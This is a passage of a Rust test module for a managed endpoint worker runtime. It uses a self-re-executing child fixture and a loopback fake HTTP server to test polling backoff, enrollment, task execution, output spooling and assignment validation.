use std::collections::BTreeMap;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::TcpListener;
use std::path::PathBuf;
use std::rc::Rc;
use std::sync::atomic::Ordering;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde_json::{json, Value};
use tokio::sync::oneshot;

use crate::agent::execution::{
    AgentDirectory, AgentExecutor, Execution, ExecutionHandlers, ExecutionPermissionOption,
    ExecutionPermissionPrompt, ExecutionPermissionResolution, ExecutionProgressKind,
    ExecutionResult,
};
use crate::custody::lock::KernelFileLock;
use crate::custody::{CustodyOptions, CustodyPreference, FileCustodyConfig};

use super::config::{
    device_credential, load_managed_config, managed_dir, save_managed_config, set_server_origin,
    validate_origin, ManagedAgentSpec, ManagedCommandSpec, ManagedConfig, ManagedWorkspaceSpec,
    MANAGED_CONFIG_SCHEMA,
};
use super::journal::{
    accept, launched_unknowns, list_mailbox, list_quarantined, load_record, mark_launched,
    mark_uploaded, pending_uploads, prune_mailbox, quarantine, record_outcome, restart_state,
};
use super::runtime::{
    published_capabilities, published_workspaces, read_task_output, task_event, workspace_dir,
    ManagedOutputStream, ManagedRuntime,
};
use super::wire::*;

/* ------------------------------- fixtures ------------------------------- */

/// Portable child-process fixture: the test binary re-executes itself.
/// `cargo test managed` never runs it directly (it is ignored); spawned
/// copies select it explicitly with `--exact ... --ignored`.
#[test]
#[ignore]
fn managed_child_fixture() {
    match std::env::var("MANAGED_CHILD_MODE").as_deref() {
        Ok("cat") => {
            let mut input = String::new();
            std::io::Read::read_to_string(&mut std::io::stdin(), &mut input).unwrap();
            print!("{input}");
        }
        Ok("fail") => {
            let mut input = String::new();
            std::io::Read::read_to_string(&mut std::io::stdin(), &mut input).unwrap();
            eprint!("fixture-error");
            std::process::exit(7);
        }
        Ok("sleep") => {
            let mut input = String::new();
            std::io::Read::read_to_string(&mut std::io::stdin(), &mut input).unwrap();
            println!("slept");
            std::thread::sleep(std::time::Duration::from_millis(400));
        }
        Ok("big") => {
            let mut input = String::new();
            std::io::Read::read_to_string(&mut std::io::stdin(), &mut input).unwrap();
            let chunk = "x".repeat(300 * 1024);
            print!("{chunk}");
        }
        Ok("env") => {
            println!(
                "MARKER={}",
                std::env::var("MANAGED_MARKER").unwrap_or_default()
            );
            println!("HOME_SET={}", std::env::var_os("HOME").is_some());
        }
        Ok("tree") => {
            let mut input = String::new();
            std::io::Read::read_to_string(&mut std::io::stdin(), &mut input).unwrap();
            let mut descendant = std::process::Command::new(std::env::current_exe().unwrap())
                .args([
                    "managed::tests::managed_child_fixture",
                    "--exact",
                    "--ignored",
                    "--nocapture",
                ])
                .env("MANAGED_CHILD_MODE", "descendant")
                .spawn()
                .unwrap();
            let pid_file = std::env::var("MANAGED_PID_FILE").unwrap();
            let tmp_pid = format!("{pid_file}.tmp");
            std::fs::write(&tmp_pid, descendant.id().to_string()).unwrap();
            std::fs::rename(&tmp_pid, &pid_file).unwrap();
            std::thread::sleep(std::time::Duration::from_secs(300));
            let _ = descendant.wait();
        }
        Ok("descendant") => {
            std::thread::sleep(std::time::Duration::from_secs(300));
        }
        Ok("binary") => {
            use std::io::Write as _;
            let mut input = Vec::new();
            std::io::Read::read_to_end(&mut std::io::stdin(), &mut input).unwrap();
            std::io::stdout()
                .write_all(&[0xFF, 0xFE, 0x61, 0xE2, 0x82, 0xAC, 0xFF])
                .unwrap();
        }
        Ok("marker") => {
            let mut input = String::new();
            std::io::Read::read_to_string(&mut std::io::stdin(), &mut input).unwrap();
            let path = std::env::var("MANAGED_MARKER_PATH").unwrap();
            let mut marker = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(path)
                .unwrap();
            marker.write_all(b"ran\n").unwrap();
            println!("completed fixture");
        }
        _ => std::process::exit(64),
    }
}

fn child_executable(mode: &str) -> (String, Vec<String>, BTreeMap<String, String>) {
    (
        std::env::current_exe()
            .unwrap()
            .to_string_lossy()
            .into_owned(),
        vec![
            "managed::tests::managed_child_fixture".to_string(),
            "--exact".to_string(),
            "--ignored".to_string(),
            "--nocapture".to_string(),
        ],
        BTreeMap::from([("MANAGED_CHILD_MODE".to_string(), mode.to_string())]),
    )
}

fn config_at(_dir: &std::path::Path, origin: &str) -> ManagedConfig {
    ManagedConfig {
        schema: MANAGED_CONFIG_SCHEMA.to_string(),
        server_origin: origin.to_string(),
        allow_insecure_loopback_http: true,
        private_ca_pem: None,
        credential_ref: Some("meshrix.managed-endpoint.credential.test".to_string()),
        endpoint_id: Some("end_0000000001".to_string()),
        organization_id: Some("org_0000000001".to_string()),
        tenant_id: Some("ten_0000000001".to_string()),
        commands: vec![],
        agent_profiles: vec![],
        workspaces: vec![],
        concurrency: Some(2),
        poll_wait_ms: Some(15),
        heartbeat_ms: Some(25),
        lease_timeout_ms: None,
        progress_flush_ms: None,
        upload_retry_ms: Some(20),
        security: super::config::ManagedSecuritySettings {
            allow_unsigned_without_policy: true,
            ..Default::default()
        },
        mailbox: super::config::MailboxSettings::default(),
        publication: super::config::PublicationBridgeSettings::default(),
    }
}

fn command_spec(mode: &str) -> ManagedCommandSpec {
    let (executable, argv, env) = child_executable(mode);
    ManagedCommandSpec {
        capability_id: "cap.child".to_string(),
        label: "Child".to_string(),
        executable,
        argv,
        working_dir: None,
        env,
        input_schema: json!({ "type": "object" }),
        revision: 1,
        enabled: true,
    }
}

fn assignment(input: Value) -> ManagedTaskAssignment {
    ManagedTaskAssignment {
        protocol: MANAGED_ENDPOINT_PROTOCOL.to_string(),
        task_id: "task_00000000000000000001".to_string(),
        endpoint_id: "end_0000000001".to_string(),
        organization_id: "org_0000000001".to_string(),
        capability_id: "cap.child".to_string(),
        capability_revision: 1,
        workspace_id: None,
        input,
        lease_id: "lease_00000000000000000001".to_string(),
        lease_seq: 1,
        signature: None,
    }
}

/* ----------------------------- fake server ------------------------------ */

type Handler = Arc<dyn Fn(&str, &Value) -> (u16, Value) + Send + Sync>;

/// Owned concurrent fixture: one owned thread per accepted connection so a
/// withheld permission HTTP ACK never blocks control polls. All threads are
/// joined on drop.
struct FakeServer {
    origin: String,
    requests: Arc<Mutex<Vec<(String, Value)>>>,
    stop: Arc<std::sync::atomic::AtomicBool>,
    acceptor: Mutex<Option<std::thread::JoinHandle<()>>>,
    workers: Arc<Mutex<Vec<std::thread::JoinHandle<()>>>>,
}

impl FakeServer {
    fn start(handler: Handler) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let workers: Arc<Mutex<Vec<std::thread::JoinHandle<()>>>> =
            Arc::new(Mutex::new(Vec::new()));
        let requests_t = requests.clone();
        let stop_t = stop.clone();
        let workers_t = workers.clone();
        let acceptor = std::thread::spawn(move || {
            for stream in listener.incoming() {
                if stop_t.load(std::sync::atomic::Ordering::SeqCst) {
                    break;
                }
                let Ok(stream) = stream else { break };
                let requests_c = requests_t.clone();
                let handler = handler.clone();
                let worker = std::thread::spawn(move || {
                    let mut stream = stream;
                    let mut reader = BufReader::new(stream.try_clone().unwrap());
                    let mut request_line = String::new();
                    if reader.read_line(&mut request_line).is_err() {
                        return;
                    }
                    let path = request_line
                        .split_whitespace()
                        .nth(1)
                        .unwrap_or("/")
                        .to_string();
                    let mut content_length = 0usize;
                    loop {
                        let mut line = String::new();
                        if reader.read_line(&mut line).is_err() || line.trim().is_empty() {
                            break;
                        }
                        if let Some((name, value)) = line.split_once(':') {
                            if name.trim().eq_ignore_ascii_case("content-length") {
                                content_length = value.trim().parse().unwrap_or(0);
                            }
                        }
                    }
                    let mut body = vec![0u8; content_length];
                    let _ = reader.read_exact(&mut body);
                    let body: Value = serde_json::from_slice(&body).unwrap_or(Value::Null);
                    requests_c
                        .lock()
                        .unwrap()
                        .push((path.clone(), body.clone()));
                    let (status, response) = handler(&path, &body);
                    let payload = serde_json::to_vec(&response).unwrap();
                    let head = format!(
                        "HTTP/1.1 {status} X\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n",
                        payload.len()
                    );
                    let _ = stream.write_all(head.as_bytes());
                    let _ = stream.write_all(&payload);
                });
                workers_t.lock().unwrap().push(worker);
            }
        });
        Self {
            origin: format!("http://127.0.0.1:{port}"),
            requests,
            stop,
            acceptor: Mutex::new(Some(acceptor)),
            workers,
        }
    }

    fn hits(&self, path: &str) -> Vec<Value> {
        self.requests
            .lock()
            .unwrap()
            .iter()
            .filter(|(p, _)| p == path)
            .map(|(_, b)| b.clone())
            .collect()
    }
}

impl Drop for FakeServer {
    fn drop(&mut self) {
        self.stop.store(true, std::sync::atomic::Ordering::SeqCst);
        // Wake the accept loop so the thread exits, then join every owned
        // fixture thread — nothing outlives the test.
        let _ = std::net::TcpStream::connect(&self.origin[7..]);
        if let Some(acceptor) = self.acceptor.lock().unwrap().take() {
            let _ = acceptor.join();
        }
        for worker in self.workers.lock().unwrap().drain(..) {
            let _ = worker.join();
        }
    }
}

/// Canonical completion ACK: the server projects the task view echoing the
/// durable outcome — a bare `{ok:true}` is never an acknowledgement.
fn ack_view(body: &Value, capability_id: &str) -> Value {
    json!({
        "task": {
            "taskId": body["taskId"],
            "requestId": "req_0000000001",
            "tenantId": "ten_0000000001",
            "organizationId": "org_0000000001",
            "endpointId": "end_0000000001",
            "capabilityId": capability_id,
            "capabilityRevision": 1,
            "input": {},
            "requester": {
                "tenantId": "ten_0000000001",
                "organizationId": "org_0000000001",
                "subjectId": "sub_0000000001",
            },
            "workItemId": "wi_0000000001",
            "state": body["state"],
            "cancelRequested": false,
            "workspaceId": "",
            "result": body["result"],
            "errorCode": body["errorCode"].as_str().unwrap_or(""),
            "createdAtMs": 1,
            "updatedAtMs": 2,
            "terminalAtMs": if body["state"] == "unknown" { json!(0) } else { json!(2) },
        },
        "idempotent": false,
    })
}

fn poll_body(assignments: Value, controls: Value, resolutions: Value) -> Value {
    json!({
        "protocol": MANAGED_ENDPOINT_PROTOCOL,
        "assignments": assignments,
        "controls": controls,
        "permissionResolutions": resolutions,
    })
}

fn start_ok(task_id: &str) -> Value {
    json!({
        "taskId": task_id,
        "leaseId": "lease_00000000000000000001",
        "leaseSeq": 1,
        "authorized": true,
        "cancelRequested": false,
    })
}

fn runtime(dir: &std::path::Path, config: &ManagedConfig) -> ManagedRuntime {
    ManagedRuntime::new_development(dir, config.clone(), "mdc_0123456789abcdef0123456789abcdef")
        .unwrap()
}

/* --------------------------------- tests -------------------------------- */

async fn run_until_server_signal(runtime: ManagedRuntime, signal: oneshot::Receiver<()>) {
    let stop = runtime.stop_handle();
    tokio::time::timeout(Duration::from_secs(5), async {
        tokio::join!(runtime.run(), async {
            let result = signal.await;
            stop.store(true, Ordering::SeqCst);
            result.unwrap();
        })
        .0
        .unwrap();
    })
    .await
    .expect("managed runtime did not reach the expected request");
}

fn assert_retry_gaps(requests: &[Instant], minimum_ms: &[u64]) {
    for (index, (&minimum, pair)) in minimum_ms.iter().zip(requests.windows(2)).enumerate() {
        let elapsed = pair[1].duration_since(pair[0]);
        assert!(
            elapsed >= Duration::from_millis(minimum),
            "gap {index}: {elapsed:?} was below {minimum}ms"
        );
    }
    assert!(requests.len() > minimum_ms.len());
}

#[tokio::test]
async fn managed_quarantined_replay_backs_off_poll_and_upload() {
    let dir = tempfile::tempdir().unwrap();
    let task = assignment(json!({}));
    quarantine(dir.path(), &task, "unevaluated", vec!["test".to_string()]).unwrap();
    let replay = poll_body(json!([task]), json!([]), json!([]));
    let polls = Arc::new(Mutex::new(Vec::new()));
    let uploads = Arc::new(Mutex::new(Vec::new()));
    let polls_h = polls.clone();
    let uploads_h = uploads.clone();
    let (signal, reached) = oneshot::channel();
    let signal = Mutex::new(Some(signal));
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let mut polls = polls_h.lock().unwrap();
            polls.push(Instant::now());
            if polls.len() == 7 {
                signal.lock().unwrap().take().unwrap().send(()).unwrap();
            }
            (200, replay.clone())
        }
        "/api/endpoints/worker/complete" => {
            let mut uploads = uploads_h.lock().unwrap();
            uploads.push(Instant::now());
            match uploads.len() {
                1 => (409, json!({})),
                2 => (429, json!({})),
                3 => (503, json!({})),
                _ => (200, ack_view(body, "cap.child")),
            }
        }
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.commands = vec![command_spec("cat")];
    run_until_server_signal(runtime(dir.path(), &config), reached).await;

    // The first sighting is not a replay; the next four repeats grow the gap.
    assert_retry_gaps(&polls.lock().unwrap(), &[0, 20, 40, 80, 160]);
    let uploads = uploads.lock().unwrap();
    assert_eq!(
        uploads.len(),
        4,
        "an acknowledged quarantine must not re-upload"
    );
    assert_retry_gaps(&uploads, &[20, 40, 80]);
    assert!(server.hits("/api/endpoints/worker/start").is_empty());
    let record = load_record(dir.path(), &task.task_id).unwrap().unwrap();
    assert_eq!(record.state, "quarantined");
    assert!(record.upload_complete);
}

#[tokio::test]
async fn managed_poll_errors_back_off_and_reset_on_valid_response() {
    let dir = tempfile::tempdir().unwrap();
    let polls = Arc::new(Mutex::new(Vec::new()));
    let polls_h = polls.clone();
    let (signal, reached) = oneshot::channel();
    let signal = Mutex::new(Some(signal));
    let server = FakeServer::start(Arc::new(move |path: &str, _: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let mut polls = polls_h.lock().unwrap();
            polls.push(Instant::now());
            let mut valid = poll_body(json!([]), json!([]), json!([]));
            match polls.len() {
                1 | 5 => (429, json!({})),
                2 => {
                    valid["protocol"] = json!("foreign");
                    (200, valid)
                }
                3 => (503, json!({})),
                6 => {
                    signal.lock().unwrap().take().unwrap().send(()).unwrap();
                    (200, valid)
                }
                _ => (200, valid),
            }
        }
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.upload_retry_ms = Some(40);
    run_until_server_signal(runtime(dir.path(), &config), reached).await;

    let polls = polls.lock().unwrap();
    assert_retry_gaps(&polls, &[40, 80, 160, 0, 40]);
    assert!(
        polls[5] - polls[4] < Duration::from_millis(250),
        "the first error after recovery must not continue the previous streak"
    );
}

#[tokio::test]
async fn managed_idle_polls_back_off_after_the_server_wait() {
    let dir = tempfile::tempdir().unwrap();
    let quiet_gaps = Arc::new(Mutex::new(Vec::new()));
    let quiet_gaps_h = quiet_gaps.clone();
    let last_reply = Mutex::new(None::<Instant>);
    let (done, reached) = oneshot::channel();
    let done = Mutex::new(Some(done));
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let mut last_reply = last_reply.lock().unwrap();
            if let Some(previous) = *last_reply {
                let mut gaps = quiet_gaps_h.lock().unwrap();
                gaps.push(previous.elapsed());
                if gaps.len() == 3 {
                    done.lock().unwrap().take().unwrap().send(()).unwrap();
                }
            }
            let wait = Duration::from_millis(body["waitMs"].as_u64().unwrap());
            std::thread::sleep(wait);
            *last_reply = Some(Instant::now());
            (200, poll_body(json!([]), json!([]), json!([])))
        }
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.poll_wait_ms = Some(20);
    run_until_server_signal(runtime(dir.path(), &config), reached).await;
    for (actual, minimum) in quiet_gaps.lock().unwrap().iter().zip([20, 40, 40]) {
        assert!(
            *actual >= Duration::from_millis(minimum),
            "quiet gap: {actual:?}"
        );
        assert!(
            *actual < Duration::from_millis(500),
            "quiet gap: {actual:?}"
        );
    }
}

#[tokio::test]
async fn managed_control_only_poll_has_no_server_wait_and_wakes_on_slot_release() {
    let dir = tempfile::tempdir().unwrap();
    let task = assignment(json!({}));
    let hooks = super::test_hooks::install(dir.path(), &task.task_id);
    let (spawned, release) = hooks.gate_spawn();
    let (control, control_seen) = oneshot::channel();
    let control = Mutex::new(Some(control));
    let (refilled, refill_seen) = oneshot::channel();
    let refilled = Mutex::new(Some(refilled));
    let first = std::sync::atomic::AtomicBool::new(true);
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let assignments = if first.swap(false, Ordering::SeqCst) {
                json!([task])
            } else {
                if body["batchSize"] == 0 {
                    if let Some(signal) = control.lock().unwrap().take() {
                        signal.send(()).unwrap();
                    }
                } else if let Some(signal) = refilled.lock().unwrap().take() {
                    signal.send(()).unwrap();
                }
                json!([])
            };
            (200, poll_body(assignments, json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok(&task.task_id)),
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.child")),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.commands = vec![command_spec("cat")];
    config.concurrency = Some(1);
    config.heartbeat_ms = None;
    config.lease_timeout_ms = Some(90_000);
    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    tokio::time::timeout(Duration::from_secs(5), async {
        let (result, ()) = tokio::join!(runtime.run(), async {
            spawned.await.unwrap();
            control_seen.await.unwrap();
            // Let the fast control reply put the poll loop into its 30s
            // wait, with the command still holding the sole slot.
            tokio::time::sleep(Duration::from_millis(50)).await;
            assert_eq!(server.hits("/api/endpoints/worker/poll").len(), 2);
            release.send(()).unwrap();
            tokio::time::timeout(Duration::from_secs(2), refill_seen)
                .await
                .expect("slot release did not wake the poll loop")
                .unwrap();
            stop.store(true, Ordering::SeqCst);
        });
        result.unwrap();
    })
    .await
    .unwrap();
    let polls = server.hits("/api/endpoints/worker/poll");
    for (body, (batch, wait)) in polls.iter().take(3).zip([(1, 15), (0, 0), (1, 15)]) {
        assert_eq!(body["batchSize"], batch);
        assert_eq!(body["waitMs"], wait);
        assert_eq!(body["leaseTimeoutMs"], 90_000);
    }
}

#[tokio::test]
async fn managed_startup_catalog_retries_transient_outage_with_backoff() {
    let dir = tempfile::tempdir().unwrap();
    let catalogs = Arc::new(Mutex::new(Vec::new()));
    let catalogs_h = catalogs.clone();
    let (signal, reached) = oneshot::channel();
    let signal = Mutex::new(Some(signal));
    let server = FakeServer::start(Arc::new(move |path: &str, _: &Value| match path {
        "/api/endpoints/worker/catalog" => {
            let mut catalogs = catalogs_h.lock().unwrap();
            catalogs.push(Instant::now());
            match catalogs.len() {
                1 => (429, json!({})),
                2 => (503, json!({})),
                _ => (200, json!({"ok": true})),
            }
        }
        "/api/endpoints/worker/poll" => {
            if let Some(tx) = signal.lock().unwrap().take() {
                let _ = tx.send(());
            }
            (200, poll_body(json!([]), json!([]), json!([])))
        }
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.upload_retry_ms = Some(40);
    run_until_server_signal(runtime(dir.path(), &config), reached).await;

    let catalogs = catalogs.lock().unwrap();
    assert_eq!(catalogs.len(), 3);
    assert_retry_gaps(&catalogs, &[40, 80]);
}

#[tokio::test]
async fn managed_startup_catalog_exits_promptly_on_stop_during_backoff() {
    let dir = tempfile::tempdir().unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, _: &Value| match path {
        "/api/endpoints/worker/catalog" => (429, json!({})),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.upload_retry_ms = Some(5_000);
    let rt = runtime(dir.path(), &config);
    let stop = rt.stop_handle();
    let stop_at = Arc::new(Mutex::new(None));
    let stop_at_h = stop_at.clone();
    let res = tokio::time::timeout(Duration::from_secs(2), async {
        tokio::join!(rt.run(), async {
            tokio::time::sleep(Duration::from_millis(80)).await;
            *stop_at_h.lock().unwrap() = Some(Instant::now());
            stop.store(true, Ordering::SeqCst);
        })
        .0
    })
    .await
    .expect("startup backoff must honor stop promptly");
    assert!(
        res.is_ok(),
        "graceful stop during startup retry must return Ok: {res:?}"
    );
    assert!(stop_at.lock().unwrap().unwrap().elapsed() < Duration::from_secs(1));
}

#[tokio::test]
async fn managed_e2e_enroll_poll_start_execute_complete() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];

    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let delivered_h = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let delivered_hc = delivered_h.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"text":"hello"}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, _body: &Value| {
        let delivered_h = delivered_hc.clone();
        match path {
            "/api/endpoints/enroll" => (
                200,
                json!({
                    "protocol": "meshrix.managed-endpoint/1",
                    "endpoint": {
                        "endpointId": "end_0000000001",
                        "tenantId": "ten_0000000001",
                        "organizationId": "org_0000000001",
                        "label": "device",
                        "kind": "workstation",
                        "state": "active",
                        "generation": 1,
                        "allowedCapabilityIds": ["cap.child"],
                        "publishedCapabilities": [],
                    },
                    "device": {
                        "endpointId": "end_0000000001",
                        "tenantId": "ten_0000000001",
                        "organizationId": "org_0000000001",
                        "generation": 1,
                    },
                }),
            ),
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                let delivered = delivered_h.swap(true, std::sync::atomic::Ordering::SeqCst);
                (
                    200,
                    poll_body(
                        if delivered {
                            json!([])
                        } else {
                            json!([assignment_json.clone()])
                        },
                        json!([]),
                        json!([]),
                    ),
                )
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/complete" => {
                completed_h.lock().unwrap().push(_body.clone());
                (200, ack_view(_body, "cap.child"))
            }
            _ => (404, json!({"ok": false, "error": "not found"})),
        }
    }));
    config.server_origin = server.origin.clone();

    // Enrollment mints and binds the credential through custody.
    let custody = crate::custody::select_custody_adapter(CustodyOptions {
        preference: CustodyPreference::File,
        file: Some(FileCustodyConfig {
            data_dir: managed_dir(dir.path()),
            wrap_secret: rand::random(),
        }),
    })
    .unwrap();
    let credential = device_credential(&config, custody.as_ref()).unwrap();
    let transport =
        super::transport::ManagedTransport::new_development(&config.server_origin, None, None)
            .unwrap();
    let enroll = transport
        .enroll("met_0123456789abcdef0123456789abcdef", &credential, &[])
        .await
        .unwrap();
    assert_eq!(enroll.endpoint.endpoint_id, "end_0000000001");
    config.endpoint_id = Some(enroll.device.endpoint_id.clone());
    config.organization_id = Some(enroll.device.organization_id.clone());

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..400 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            let _ = handle.await;
        })
        .await;

    let outcomes = completed.lock().unwrap();
    assert!(!outcomes.is_empty());
    // Every upload carries the identical durable outcome — concurrent lane
    // retries are server-idempotent, never a second effect.
    assert!(outcomes.windows(2).all(|w| w[0] == w[1]));
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
    // The child echoes stdin; the fixture harness may surround it with
    // runner output, so check the echoed content is present.
    assert!(outcomes[0]["result"]["stdout"]["preview"]
        .as_str()
        .unwrap()
        .contains("{\"text\":\"hello\"}"));
    assert!(!server.hits("/api/endpoints/worker/start").is_empty());
}

#[tokio::test]
async fn managed_nonzero_exit_is_failed_not_succeeded() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("fail")];
    let server = FakeServer::start(Arc::new(|path: &str, _body: &Value| match path {
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => (200, ack_view(_body, "cap.child")),
        _ => (200, json!({"ok": true})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    runtime
        .execute_assignment(&assignment(json!({})))
        .await
        .unwrap();
    let outcomes = server.hits("/api/endpoints/worker/complete");
    assert_eq!(outcomes[0]["state"], json!("failed"));
    assert_eq!(outcomes[0]["result"]["exitCode"], json!(7));
    assert_eq!(
        outcomes[0]["result"]["stderr"]["preview"],
        json!("fixture-error")
    );
}

#[tokio::test]
async fn managed_large_output_stays_uploadable_with_bounded_result() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("big")];
    let server = FakeServer::start(Arc::new(|path: &str, _body: &Value| match path {
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => (200, ack_view(_body, "cap.child")),
        _ => (200, json!({"ok": true})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    runtime
        .execute_assignment(&assignment(json!({})))
        .await
        .unwrap();
    let outcomes = server.hits("/api/endpoints/worker/complete");
    assert_eq!(outcomes.len(), 1);
    let result = &outcomes[0]["result"];
    let bytes = result["stdout"]["bytes"].as_u64().unwrap();
    assert!(bytes >= 300 * 1024, "expected >=300KiB, got {bytes}");
    assert_eq!(result["stdout"]["truncated"], json!(true));
    assert!(result["stdout"]["preview"].as_str().unwrap().len() <= 16 * 1024);
    assert!(result["outputRef"].as_str().unwrap().starts_with("task."));
    // The full output stays in the private spool, readable by task id.
    // The full output stays in the private spool — byte-exact chunked reads.
    let first = read_task_output(
        dir.path(),
        "task_00000000000000000001",
        ManagedOutputStream::Stdout,
        0,
        65_536,
    )
    .unwrap();
    assert!(first.total_bytes >= 300 * 1024);
    let tail = read_task_output(
        dir.path(),
        "task_00000000000000000001",
        ManagedOutputStream::Stdout,
        first.next_offset,
        65_536,
    )
    .unwrap();
    assert_eq!(tail.offset, first.next_offset);
    assert!(tail.bytes.iter().all(|b| *b == b'x'));
    assert!(read_task_output(
        dir.path(),
        "task_00000000000000000001",
        ManagedOutputStream::Stdout,
        0,
        0,
    )
    .is_err());
    assert!(read_task_output(
        dir.path(),
        "task_00000000000000000001",
        ManagedOutputStream::Stdout,
        first.total_bytes + 1,
        1,
    )
    .is_err());
}

#[tokio::test]
async fn managed_input_schema_rejects_before_effects() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    let mut spec = command_spec("cat");
    spec.input_schema = json!({
        "type": "object",
        "required": ["name"],
        "properties": { "name": { "type": "string" } },
        "additionalProperties": false,
    });
    config.commands = vec![spec];
    let server = FakeServer::start(Arc::new(|path: &str, _body: &Value| match path {
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/complete" => (200, ack_view(_body, "cap.child")),
        _ => (200, json!({"ok": true})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    runtime
        .execute_assignment(&assignment(json!({"wrong": true})))
        .await
        .unwrap();
    let outcomes = server.hits("/api/endpoints/worker/complete");
    assert_eq!(outcomes[0]["state"], json!("failed"));
    assert_eq!(outcomes[0]["errorCode"], json!("managed_input_invalid"));
    // No process output was produced.
    assert!(managed_dir(dir.path())
        .join("spool")
        .read_dir()
        .map(|mut d| d.next().is_none())
        .unwrap_or(true));
}

#[tokio::test]
async fn managed_wrong_identity_revision_lease_rejected() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let server = FakeServer::start(Arc::new(|_path: &str, _body: &Value| {
        (200, json!({"ok": true}))
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);

    let mut foreign = assignment(json!({}));
    foreign.organization_id = "org_other".to_string();
    assert_eq!(
        runtime.execute_assignment(&foreign).await.unwrap_err().code,
        "managed_assignment_foreign"
    );

    let mut stale = assignment(json!({}));
    stale.capability_revision = 2;
    assert_eq!(
        runtime.execute_assignment(&stale).await.unwrap_err().code,
        "managed_capability_revision_mismatch"
    );

    let mut unpublished = assignment(json!({}));
    unpublished.capability_id = "cap.unknown".to_string();
    assert_eq!(
        runtime
            .execute_assignment(&unpublished)
            .await
            .unwrap_err()
            .code,
        "managed_capability_unpublished"
    );

    let mut wrong_protocol = assignment(json!({}));
    wrong_protocol.protocol = "meshrix.other/9".to_string();
    assert_eq!(
        runtime
            .execute_assignment(&wrong_protocol)
            .await
            .unwrap_err()
            .code,
        "managed_assignment_protocol_invalid"
    );
}

#[tokio::test]
async fn managed_heartbeat_runs_during_long_work() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("sleep")];
    let progress = Arc::new(Mutex::new(Vec::<Value>::new()));
    let progress_h = progress.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let assignment_json = serde_json::to_value(assignment(json!({}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            *polls_h.lock().unwrap() += 1;
            let assignments = if *polls_h.lock().unwrap() == 1 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            progress_h.lock().unwrap().push(body.clone());
            (200, json!({"ok": true}))
        }
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.child")),
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
